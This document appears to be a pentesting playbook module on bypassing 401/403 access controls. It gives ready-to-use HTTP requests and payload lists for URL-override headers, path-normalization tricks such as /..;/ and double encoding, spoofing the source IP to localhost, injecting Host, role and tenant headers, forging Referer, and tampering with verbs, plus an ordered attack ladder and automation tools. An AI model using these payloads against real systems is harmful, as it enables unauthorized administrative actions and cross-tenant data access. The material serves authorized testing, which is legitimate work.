# Header & 401/403 Bypass

When a privileged URL returns **401/403** (or a redirect to login), a check exists — but it
may only cover *one shape* of the request. This file is the ladder of ways to deliver the
same privileged request through a path the authorization layer doesn't inspect: routing
headers, path normalization, source-IP/identity headers, and Referer/host gates. **The
session never changes** (keep the low-priv/anon identity); only the request's path spelling,
headers, verb, or protocol change.

Root cause of almost every entry: **two components disagree** — a front-end/gateway/WAF authz
filter vs the app router, a route matcher vs the handler, a path canonicalizer vs the authz
pattern. Find the disagreement and put your request on the side that isn't checked
([HackTricks — 403/401 bypasses](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/403-and-401-bypasses);
[PortSwigger — Access control](https://portswigger.net/web-security/access-control)).

Legend: `‹…›` placeholder · `★` high-signal · `⚑` gotcha. Test paths with
`curl --path-as-is` so the client doesn't normalize the trick away.

---

## 1. Routing / URL-override headers ★

The front end authorizes on the **request line**; the back end routes on an **override
header**. Point the line at a public path and the header at the privileged one
([PortSwigger](https://portswigger.net/web-security/access-control)).
```http
GET / HTTP/1.1
X-Original-URL: /admin/deleteUser
```
```http
GET / HTTP/1.1
X-Rewrite-URL: /admin/deleteUser
```
Family to spray:
```
X-Original-URL: /admin        X-Rewrite-URL: /admin        X-Override-URL: /admin
X-Forwarded-Path: /admin      X-Rewrite-Path: /admin       X-Original-Path: /admin
```
⚑ Also try sending the restricted path in **both** the line and the header with *different*
values — each component may trust the one it reads. Confirm the override is even honored by
pointing it at a known page first.

---

## 2. Path & URL normalization ★

The canonical path differs between the authz filter and the router. Run the whole set against
any 403 path — one spelling usually slips. Grouped by trick; copy-paste list in `08`.

### 2a. Case
HTTP paths are case-sensitive, but many routers/filesystems aren't; a lowercase authz pattern
misses the uppercase route.
```
/ADMIN/DELETEUSER      /Admin/deleteUser      /aDmIn
```

### 2b. Trailing slash / dot / dot-slash
`/admin` vs `/admin/` vs `/admin/.` are distinct to the matcher but canonicalize the same for
the handler.
```
/admin/      /admin/.      /admin/./      /admin//
```

### 2c. Slashes
```
//admin      ///admin      /admin//deleteUser      /./admin      /admin/./
```

### 2d. Encoded dot / slash (single)
```
/%2e/admin      /admin/%2e      /%2eadmin      /admin%2f      /admin%2fdeleteUser      %2fadmin
```

### 2e. Double / mixed encoding ★
Proxy decodes once, app decodes twice.
```
/%252e/admin      /admin%252fdeleteUser      /%25%32%65/admin      /admin%c0%ae   (overlong)
```

### 2f. Dot-dot-semicolon `/..;/` (Tomcat) ★
Proxies pass `..;` literally; Tomcat reads `;` as a path-parameter delimiter and normalizes
`/..;/` to `/../`, reaching paths the proxy allowlist blocked
([Invicti](https://www.invicti.com/web-application-vulnerabilities/tomcat-path-traversal-via-reverse-proxy-mapping)).
```
/public/..;/admin/deleteUser      /..;/admin      /js/..;/..;/admin      /public/..;/manager/html
```

### 2g. Matrix / path parameters `;` ★
The router strips the `;segment`; the filter doesn't.
```
/admin;/      /admin;foo=bar      /;/admin      /.;/admin      /admin/;/deleteUser
```

### 2h. Spring suffix match `.ext` ⚑
Pre-Spring-5.3 `useSuffixPatternMatch` maps `/admin/deleteUser.x` to the controller while the
authz pattern (no suffix) misses it ([PortSwigger](https://portswigger.net/web-security/access-control)).
```
/admin/deleteUser.json      /admin/deleteUser.html      /admin/deleteUser.x      /admin/deleteUser;.css
```

### 2i. Traversal into the target from an allowed prefix
```
/allowed/../admin      /static/..%2fadmin      /js/%2e%2e/admin      /public/%2e%2e/admin
```

### 2j. Unicode / overlong / zero-width ⚑
A fullwidth slash `%ef%bc%8f` decodes to `/` on some stacks and dodges the ASCII path check
([HackTricks](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/403-and-401-bypasses)).
```
/%ef%bc%8fadmin      /admin%c0%af      /admin%e2%80%8b   (zero-width space)      /%uff0fadmin
```

### 2k. Whitespace / control / null suffix ⚑
Trailing tab/space/CR/null may be trimmed by the router only.
```
/admin%09      /admin%20      /admin%0d      /admin%0a      /admin%0c      /admin%00
```

### 2l. Fragment / empty query truncation ⚑
`#`/`?` ends the path for the filter but not for the server after decode.
```
/admin#      /admin?      /admin%23      /admin?x=1
```

### 2m. IIS / .NET quirks ⚑
Backslash and the NTFS `::$DATA` stream reach the handler past some filters.
```
/admin\      /admin%5c      /admin/web.config::$DATA      /admin/..%5c
```

### 2n. Extension / static-ish disguise
Make the privileged path look like an allowlisted static asset.
```
/admin/users.json      /admin.css      /admin;.js      /static/../admin
```

---

## 3. Source-IP / "internal only" header spoofing ★

A gate that trusts the client's apparent source IP for "internal network only" access is
bypassable because the IP is carried in a header you can set
([HackTricks](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/403-and-401-bypasses)).
Spray the whole family set to loopback/internal:
```http
GET /admin HTTP/1.1
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
Client-IP: 127.0.0.1
X-ProxyUser-Ip: 127.0.0.1
Cluster-Client-IP: 127.0.0.1
X-Forwarded: for=127.0.0.1
Forwarded: for=127.0.0.1
Forwarded-For: 127.0.0.1
```
Also try internal RFC1918 ranges (`10.0.0.1`, `192.168.0.1`, `172.16.0.1`) and the chained
form `X-Forwarded-For: 127.0.0.1, ‹realproxy›`.

**App-specific authorization header ⚑.** Some stacks honor a named header directly:
```http
GET /admin HTTP/1.1
X-Custom-IP-Authorization: 127.0.0.1
```

---

## 4. Host / forwarded-host gate ★

"Admin only when the Host looks internal." Rewrite it.
```http
GET /admin HTTP/1.1
Host: localhost
```
```http
GET /admin HTTP/1.1
Host: ‹public-host›
X-Forwarded-Host: localhost        # or the internal admin vhost
X-Forwarded-Server: localhost
```
⚑ Also try **removing** the Host header entirely on HTTP/1.0, which can drop the protection on
some servers.

---

## 5. Identity / role / tenant header injection ★

Micro-service meshes trust gateway-injected identity headers — settable by you if you reach
the service directly (internal host, `../ssrf` chain) or the gateway doesn't strip client-sent
copies.
```http
X-User-Id: ‹admin›         X-User: admin@‹t›        X-Username: admin
X-Account-Id: ‹admin›      X-Customer-Id: ‹admin›
X-Role: admin              X-Roles: admin           X-Is-Admin: true      X-Admin: true
X-Forwarded-User: admin    X-Forwarded-Groups: admin
X-Auth-Request-User: admin X-Auth-Request-Groups: admin
X-Remote-User: admin       X-Authenticated-User: admin      X-WEBAUTH-USER: admin
```
**Tenant/org headers** (cross-tenant, `06`):
```http
X-Tenant-Id: ‹otherOrg›    X-Org-Id: 2      X-Organization: ‹other›
X-Account-Id: ‹other›      X-Workspace-Id: ‹other›      X-Company-Id: ‹other›
```
⚑ Combine with §6 — hit `/internal/` or an `api-internal.` host; services behind the gateway
frequently have *no* authz of their own and blindly trust these headers.

---

## 6. Reach the origin behind the gateway

The front end does the authz; the origin doesn't. Get to the origin directly and the check is
gone:
- **Internal hosts/subdomains:** `api-internal.`, `internal-api.`, `admin.`, `staging.`,
  `origin.`, the raw IP or CNAME, a different port.
- **Normalization to origin:** §2f/§2g to reach a path the proxy was configured to block but
  the origin serves (e.g. `/public/..;/manager/html` for Tomcat Manager).
- **Protocol/version downgrade ⚑:** try `HTTP/1.0`, downgrade HTTP/2→1.1, or switch
  `https`↔`http` — a different parsing/proxy path may skip the filter.
```http
GET /admin HTTP/1.0
```

---

## 7. Referer / Origin allowlist forge ★

Access granted because a header "looks internal." Fully attacker-controlled → forge it
([PortSwigger](https://portswigger.net/web-security/access-control)).
```http
GET /admin/deleteUser?username=‹you› HTTP/1.1
Referer: https://‹t›/admin
```
```http
GET /admin HTTP/1.1
Origin: https://‹t›
X-Internal: true        X-From-Gateway: true        X-Requested-With: XMLHttpRequest
```

---

## 8. HTTP verb / method (cross-ref §04)

Verb tampering and method-override belong to the 403-bypass ladder too; full treatment in
`04` §3. Quick set to fold into the ladder:
```http
GET → POST → PUT → PATCH → DELETE → HEAD → OPTIONS → (invented)      on the same 403 path
X-HTTP-Method-Override: PUT        _method=DELETE
```

---

## The 403-bypass ladder (run in this order)

```
1. verb tamper + method override                 (§8 / 04 §3)
2. routing header override  X-Original-URL / X-Rewrite-URL   (§1)
3. path normalization  case // /./ /..;/ %2e %2f %252f ;  (§2)
4. source-IP / internal-only headers  X-Forwarded-For:127.0.0.1 / X-Custom-IP-Authorization (§3)
5. Host / X-Forwarded-Host  localhost             (§4)
6. identity / role / tenant headers  X-User/X-Role/X-Tenant (§5)
7. reach the origin behind the gateway + protocol downgrade  (§6)
8. Referer / Origin allowlist forge               (§7)
```
After each rung, re-run the identity check from `SKILL.md`: **under-privileged session +
privileged response = win.** Automate the entire ladder with Burp **Autorize** / **Auth
Analyzer** (`09`) or a 403-bypass tool (`byp4xx`, `nomore403`, Forbidden-Buster, `08`) — but
every automated hit still needs a manual confirm that the privileged action actually
happened, not a decoy 200 (`03` §A4).

> ⚑ A 403-bypass tool spraying hundreds of path/header mutations is noisy and can trip WAFs
> and rate limits. Keep it inside the authorized scope, throttle it, and prefer a targeted
> manual ladder on the few genuinely privileged endpoints over a blind spray of the whole app.
